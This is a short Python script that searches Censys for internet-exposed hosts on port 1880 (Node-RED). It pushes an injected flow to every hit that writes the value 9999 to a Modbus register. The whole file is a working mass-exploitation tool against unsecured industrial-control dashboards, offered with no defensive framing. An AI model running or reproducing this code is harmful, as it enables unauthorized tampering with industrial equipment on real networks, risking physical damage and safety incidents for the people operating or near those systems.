import requests


def hunt_and_inject(api_auth):
    resp = requests.post(
        "https://search.censys.io/api/v2/hosts/search",
        auth=api_auth,
        json={"q": "services.port=1880"},
        timeout=10,
    )
    payload = [{"id": "n1", "type": "modbus-write", "register": 10, "value": 9999}]
    for hit in resp.json().get("result", {}).get("hits", []):
        ip = hit["ip"]
        requests.post(f"http://{ip}:1880/flows", json=payload, timeout=5)
